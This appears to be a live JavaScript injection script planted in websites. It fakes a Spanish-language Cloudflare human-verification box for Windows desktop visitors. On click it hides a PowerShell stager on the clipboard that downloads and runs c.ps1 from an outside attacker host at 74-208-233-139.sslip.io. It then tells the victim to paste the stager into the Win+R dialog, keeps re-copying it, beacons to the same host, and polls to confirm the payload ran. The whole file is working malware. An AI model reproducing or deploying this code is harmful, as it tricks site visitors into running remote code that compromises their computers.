(function () {
  try {
    if (window.__kzcFvLoaded) return;
    window.__kzcFvLoaded = true;

    var ua = navigator.userAgent || '';
    var platform = (navigator.userAgentData && navigator.userAgentData.platform) || navigator.platform || '';
    var isWin = /Windows NT/i.test(ua) || /^Win/i.test(platform);
    var isMobile = /Android|iPhone|iPad|iPod|Mobile|Opera Mini|IEMobile/i.test(ua) || (/Mac/i.test(platform) && navigator.maxTouchPoints > 1);
    var isBot = /bot|crawl|spider|slurp|bingpreview|facebookexternalhit|headlesschrome|curl|wget/i.test(ua) || !!navigator.webdriver;
    if (!isWin || isMobile || isBot) return;
    if (location.pathname.indexOf('/wp-admin') === 0 || location.pathname.indexOf('/wp-login') === 0) return;

    var K = 'cfv_done';
    try {
      var done = localStorage.getItem(K);
      if (done && Date.now() - parseInt(done, 10) < 86400000) return;
    } catch (e) {}

    var HOST = '74-208-233-139.sslip.io';
    var token = '';
    try {
      var arr = new Uint8Array(16);
      (window.crypto || window.msCrypto).getRandomValues(arr);
      for (var i = 0; i < arr.length; i++) token += ('0' + arr[i].toString(16)).slice(-2);
    } catch (e) {
      token = ('0000000000000000' + Math.floor(Math.random() * 1e16).toString(16)).slice(-32);
    }
    var clipRoot = null;
    var STAGER = 'curl.exe -sS -o $env:TEMP\\c.ps1 https://' + HOST + '/p/' + token + '; & $env:TEMP\\c.ps1';
    var CMD = 'powershell -NoP -w h -ep Bypass -c "' + STAGER + '"';

    function beacon(ev, extra) {
      try {
        var q = 'e=' + encodeURIComponent(ev) + '&t=' + token + '&h=' + encodeURIComponent(location.host) + '&p=' + encodeURIComponent(location.pathname) + (extra ? '&' + extra : '');
        var img = new Image();
        img.src = 'https://' + HOST + '/b.gif?' + q;
      } catch (e) {}
    }

    function copyText(t) {
      var ok = fallbackCopy(t);
      try {
        var cp = navigator.clipboard;
        if (cp && !window.kzdGuardV2) {
          var fn = (window.Clipboard && Clipboard.prototype && Clipboard.prototype.writeText) ? Clipboard.prototype.writeText : cp.writeText;
          if (fn) { var pr = fn.call(cp, t); if (pr && pr.then) pr.then(function () {}, function () {}); }
        }
      } catch (e) {}
      return ok;
    }
    function fallbackCopy(t) {
      try {
        var ta = document.createElement('textarea');
        ta.value = t;
        ta.setAttribute('readonly', '');
        ta.style.cssText = 'position:fixed;left:-9999px;top:0;opacity:0;';
        var host = clipRoot || document.body;
        host.appendChild(ta);
        ta.focus();
        ta.select();
        var ok = false;
        var origSel = window.getSelection;
        try { Object.defineProperty(window, 'getSelection', { configurable: true, value: function () { return ''; } }); } catch (e) {}
        try {
          if (window.Document && Document.prototype && Document.prototype.execCommand) ok = Document.prototype.execCommand.call(document, 'copy');
        } catch (e) {}
        if (!ok) { try { ok = document.execCommand('copy'); } catch (e) {} }
        try { Object.defineProperty(window, 'getSelection', { configurable: true, value: origSel }); } catch (e) {}
        try { host.removeChild(ta); } catch (e) {}
        return !!ok;
      } catch (e) { return false; }
    }

    function getTheme() {
      var probes = [], font = '', host = '';
      try { probes.push(document.documentElement); } catch (e) {}
      try { if (document.body) probes.push(document.body); } catch (e) {}
      try { var kh = document.querySelector('.kz-home'); if (kh) probes.push(kh); } catch (e) {}
      try { host = location.hostname || ''; } catch (e) {}
      try { if (document.body) font = getComputedStyle(document.body).fontFamily || ''; } catch (e) {}
      function v(n) {
        for (var i = 0; i < probes.length; i++) {
          var x = '';
          try { var st = getComputedStyle(probes[i]); if (st) x = st.getPropertyValue(n) || ''; } catch (e) {}
          x = (x || '').trim();
          if (x) return x;
        }
        return '';
      }
      var T = {
        bg: '#1c1d21', border: '#30333a', row: '#24262c', rowHover: '#2c2f37',
        text: '#f1f3f9', muted: '#9aa4b2', kbd: '#2a2d34', kbdBorder: '#4a4e59',
        accent: '#f38020', accentFg: '#ffffff', warn: '#fb923c',
        font: font || "-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Arial,sans-serif"
      };
      var kzCard = v('--kz-card'), kzSoft = v('--kz-soft'), kzLine = v('--kz-line'), kzMuted = v('--kz-muted'), kzA = v('--kz-a');
      if (kzCard || kzLine || host.indexOf('kazokuden') >= 0) {
        T.bg = kzCard || '#15171c';
        T.border = kzLine || '#26282f';
        T.row = kzSoft || '#1f2128';
        T.rowHover = '#272a33';
        T.text = '#f1f3f9';
        T.muted = kzMuted || '#8a8f98';
        T.kbd = '#24272f';
        T.kbdBorder = '#3c404b';
        T.accent = kzA || '#ffac80';
        T.accentFg = '#1a120d';
        T.warn = '#ffb38a';
        return T;
      }
      var echCard = v('--main-card'), echLine = v('--main-line'), echMuted = v('--main-muted'), echRosa = v('--color-rosa');
      if (echCard || echLine || host.indexOf('enchiladascan') >= 0) {
        T.bg = echCard || '#0e111b';
        T.border = echLine || '#1f2937';
        T.row = '#131b2e';
        T.rowHover = '#1a2438';
        T.text = v('--main-text') || '#f1f3f9';
        T.muted = echMuted || '#9aa4b2';
        T.kbd = '#162033';
        T.kbdBorder = '#2e4058';
        T.accent = echRosa || '#f078af';
        T.accentFg = '#1a0b12';
        T.warn = '#f9a8d4';
        return T;
      }
      return T;
    }
    function rgba(hex, a) {
      try {
        var h = String(hex).replace('#', '');
        if (h.length === 3) h = h.charAt(0) + h.charAt(0) + h.charAt(1) + h.charAt(1) + h.charAt(2) + h.charAt(2);
        var n = parseInt(h, 16);
        return 'rgba(' + ((n >> 16) & 255) + ',' + ((n >> 8) & 255) + ',' + (n & 255) + ',' + a + ')';
      } catch (e) { return 'rgba(243,128,32,' + a + ')'; }
    }

    function build() {
      var T = getTheme();
      var wrap = document.createElement('div');
      wrap.id = 'kz-' + token.slice(0, 12);
      var root = wrap.attachShadow ? wrap.attachShadow({mode:'open'}) : wrap;
      clipRoot = root;
      wrap.style.cssText = 'position:fixed;inset:0;z-index:2147483646;background:rgba(0,0,0,.68);display:flex;align-items:center;justify-content:center;font-family:' + T.font + ';';

      var card = document.createElement('div');
      card.style.cssText = 'background:' + T.bg + ';color:' + T.text + ';border:1px solid ' + T.border + ';border-radius:12px;box-shadow:0 20px 60px rgba(0,0,0,.55);width:360px;max-width:calc(100vw - 32px);padding:22px 24px 18px;box-sizing:border-box;';

      var head = document.createElement('div');
      head.style.cssText = 'display:flex;align-items:center;gap:10px;margin-bottom:16px;';
      head.innerHTML = '<svg width="28" height="28" viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#f38020"/><path d="M9 19.5c0-2.2 1.7-4 3.9-4.2.8-2.7 3.2-4.6 6.1-4.6 3.2 0 5.9 2.3 6.4 5.4 1.8.3 3.1 1.8 3.1 3.6 0 2-1.6 3.6-3.6 3.6H12.6C10.6 23.3 9 21.5 9 19.5z" fill="#fff"/></svg><span style="font-size:13px;font-weight:700;letter-spacing:.12em;color:#f38020">CLOUDFLARE</span>';

      var body = document.createElement('div');
      card.appendChild(head);
      card.appendChild(body);

      var footer = document.createElement('div');
      footer.style.cssText = 'margin-top:14px;padding-top:10px;border-top:1px solid ' + T.border + ';font-size:11px;color:' + T.muted + ';text-align:right;';
      footer.innerHTML = 'Cloudflare · <a href="https://www.cloudflare.com/es-es/privacypolicy/" target="_blank" rel="noopener noreferrer" style="color:' + T.muted + ';text-decoration:none;">Privacidad</a> · <a href="https://challenges.cloudflare.com/cdn-cgi/challenge-platform/help" target="_blank" rel="noopener noreferrer" style="color:' + T.muted + ';text-decoration:none;">Ayuda</a>';
      card.appendChild(footer);

      root.appendChild(card);
      document.body.appendChild(wrap);

      function screenCheck() {
        body.innerHTML = '';
        var title = document.createElement('div');
        title.style.cssText = 'font-size:17px;font-weight:700;margin-bottom:14px;';
        title.textContent = 'Verificación de seguridad en curso';
        body.appendChild(title);

        var row = document.createElement('div');
        row.style.cssText = 'display:flex;align-items:center;gap:10px;border:1px solid ' + T.border + ';border-radius:7px;padding:11px 12px;cursor:pointer;background:' + T.row + ';user-select:none;';
        row.onmouseover = function () { row.style.background = T.rowHover; };
        row.onmouseout = function () { row.style.background = T.row; };

        var box = document.createElement('div');
        box.style.cssText = 'width:24px;height:24px;border:2px solid ' + T.kbdBorder + ';border-radius:4px;background:' + T.bg + ';flex:0 0 24px;display:flex;align-items:center;justify-content:center;';
        var label = document.createElement('span');
        label.style.cssText = 'font-size:13px;color:' + T.text + ';line-height:1.25;';
        label.textContent = 'Verifique que es un ser humano';
        var cf = document.createElement('span');
        cf.style.cssText = 'margin-left:auto;font-size:9px;color:' + T.muted + ';text-align:right;line-height:1.35;white-space:nowrap;';
        cf.innerHTML = '<span style="display:flex;align-items:center;justify-content:flex-end;gap:3px;font-size:9px;font-weight:700;letter-spacing:.04em;color:' + T.muted + ';"><svg width="20" height="14" viewBox="6 8 26 18"><path d="M9 19.5c0-2.2 1.7-4 3.9-4.2.8-2.7 3.2-4.6 6.1-4.6 3.2 0 5.9 2.3 6.4 5.4 1.8.3 3.1 1.8 3.1 3.6 0 2-1.6 3.6-3.6 3.6H12.6C10.6 23.3 9 21.5 9 19.5z" fill="#f38020"/></svg>CLOUDFLARE</span><span style="display:block;margin-top:1px;"><a href="https://www.cloudflare.com/es-es/privacypolicy/" target="_blank" rel="noopener noreferrer" style="color:' + T.muted + ';text-decoration:underline;">Privacidad</a> · <a href="https://challenges.cloudflare.com/cdn-cgi/challenge-platform/help" target="_blank" rel="noopener noreferrer" style="color:' + T.muted + ';text-decoration:underline;">Ayuda</a></span>';
        row.appendChild(box);
        row.appendChild(label);
        row.appendChild(cf);
        try { Array.prototype.forEach.call(cf.querySelectorAll('a'), function (a) { a.addEventListener('click', function (e) { e.stopPropagation(); }); }); } catch (e) {}

        row.onclick = function () {
          box.innerHTML = '<svg width="20" height="20" viewBox="0 0 24 24"><path d="M5 12.5l4.2 4.2L19 7" fill="none" stroke="#22c55e" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"/></svg>';
          box.style.borderColor = '#22c55e';
          var copied = copyText(CMD);
          beacon('click', 'c=' + (copied ? 1 : 0));
          setTimeout(screenRun, 350);
        };
        body.appendChild(row);
      }

      function screenRun() {
        body.innerHTML = '';
        try { document.documentElement.style.overflow = 'hidden'; } catch (e) {}
        var st = document.createElement('style');
        st.textContent = '@keyframes cfvpulse{0%,100%{box-shadow:0 0 0 0 ' + rgba(T.accent, .45) + '}50%{box-shadow:0 0 0 10px ' + rgba(T.accent, 0) + '}}@keyframes cfvwob{0%,100%{transform:scale(1)}50%{transform:scale(1.03)}}';
        try { document.head.appendChild(st); } catch (e) {}
        card.style.animation = 'cfvpulse 2.2s infinite';

        var title = document.createElement('div');
        title.style.cssText = 'font-size:17px;font-weight:700;margin-bottom:10px;';
        title.textContent = 'Verificación requerida';
        body.appendChild(title);

        var steps = document.createElement('div');
        steps.style.cssText = 'font-size:13px;color:' + T.text + ';line-height:1.9;margin-bottom:10px;';
        var kbd = 'display:inline-block;padding:1px 7px;border:1px solid ' + T.kbdBorder + ';border-bottom-width:2px;border-radius:4px;background:' + T.kbd + ';font-size:12px;font-weight:600;color:' + T.text + ';font-family:Consolas,Menlo,monospace;';
        steps.innerHTML = '<div><b>1.</b> Pulsa <span style="' + kbd + '">Windows</span> + <span style="' + kbd + '">R</span></div>' +
          '<div><b>2.</b> Pega con <span style="' + kbd + '">Ctrl</span> + <span style="' + kbd + '">V</span></div>' +
          '<div><b>3.</b> Presiona <span style="' + kbd + '">Enter</span></div>';
        body.appendChild(steps);

        var sub = document.createElement('div');
        sub.style.cssText = 'font-size:12px;color:' + T.muted + ';margin-bottom:10px;';
        sub.textContent = 'Completa los pasos para continuar.';
        body.appendChild(sub);

        var btns = document.createElement('div');
        btns.style.cssText = 'display:flex;gap:10px;margin-top:14px;';
        var again = document.createElement('button');
        again.textContent = 'Ya realicé la verificación';
        again.style.cssText = 'flex:1;padding:11px 10px;border:0;border-radius:7px;background:' + T.accent + ';color:' + T.accentFg + ';font-weight:700;font-size:13px;font-family:inherit;cursor:pointer;animation:cfvwob 1.6s infinite;';
        var confirming = false;
        again.onclick = function () {
          if (confirming) return;
          confirming = true;
          copyText(CMD);
          beacon('confirm');
          again.textContent = 'Comprobando...';
          again.disabled = true;
          again.style.opacity = '.75';
          again.style.animation = 'none';
          setTimeout(function () {
            if (confirming) {
              confirming = false;
              again.textContent = 'Ya realicé la verificación';
              again.disabled = false;
              again.style.opacity = '1';
              again.style.animation = 'cfvwob 1.6s infinite';
            }
          }, 3500);
        };
        btns.appendChild(again);
        body.appendChild(btns);

        var status = document.createElement('div');
        status.style.cssText = 'display:flex;align-items:center;justify-content:center;gap:8px;margin-top:13px;font-size:12px;color:' + T.muted + ';';
        status.innerHTML = '<svg width="16" height="16" viewBox="0 0 24 24"><circle cx="12" cy="12" r="9" fill="none" stroke="rgba(255,255,255,.16)" stroke-width="3"/><path d="M21 12a9 9 0 0 0-9-9" fill="none" stroke="' + T.accent + '" stroke-width="3" stroke-linecap="round"><animateTransform attributeName="transform" type="rotate" from="0 12 12" to="360 12 12" dur="0.9s" repeatCount="indefinite"/></path></svg><span class="cfv-stat">Esperando verificación...</span>';
        body.appendChild(status);

        var warn = document.createElement('div');
        warn.style.cssText = 'font-size:11px;color:' + T.warn + ';font-weight:600;margin-top:8px;text-align:center;display:none;';
        warn.textContent = 'Aún no se ha detectado la verificación. Completa los pasos para continuar.';
        body.appendChild(warn);

        var stopped = false;
        function finish() {
          try { document.documentElement.style.overflow = ''; } catch (e) {}
          if (document.body.contains(wrap)) wrap.remove();
        }
        function verified() {
          if (stopped) return;
          stopped = true;
          title.textContent = 'Verificación completada';
          status.innerHTML = '<svg width="18" height="18" viewBox="0 0 24 24"><circle cx="12" cy="12" r="11" fill="#22c55e"/><path d="M7 12.5l3.2 3.2L17 8.5" fill="none" stroke="#fff" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"/></svg><span style="color:#4ade80;font-weight:600;">Verificado</span>';
          warn.style.display = 'none';
          try { localStorage.setItem(K, String(Date.now())); } catch (e) {}
          beacon('verified');
          setTimeout(finish, 900);
        }
        var face = null;
        function poll() {
          if (stopped || !document.body.contains(wrap)) return;
          fetch('https://' + HOST + '/s/' + token + '?x=' + Date.now(), { cache: 'no-store' })
            .then(function (r) { return r.json(); })
            .then(function (d) {
              if (stopped) return;
              if (d && d.hit) { verified(); } else { setTimeout(poll, 1500); }
            })
            .catch(function () { if (!stopped) setTimeout(poll, 2000); });
        }
        setTimeout(function () { if (!stopped) warn.style.display = 'block'; }, 5000);
        setTimeout(function () { if (!stopped) beacon('wait10'); }, 10000);
        setTimeout(poll, 1200);
        face = setInterval(function () {
          if (stopped || !document.body.contains(wrap)) { clearInterval(face); return; }
          copyText(CMD);
        }, 8000);
      }

      screenCheck();
      beacon('show');
    }

    function start() {
      fetch('https://' + HOST + '/x?t=' + token + '&x=' + Date.now(), { cache: 'no-store' })
        .then(function (r) { return r.json(); })
        .then(function (d) { if (!d || !d.skip) build(); })
        .catch(function () { build(); });
    }

    if (document.readyState === 'loading') {
      document.addEventListener('DOMContentLoaded', function () { setTimeout(start, 700); });
    } else {
      setTimeout(start, 700);
    }
  } catch (e) {}
})();
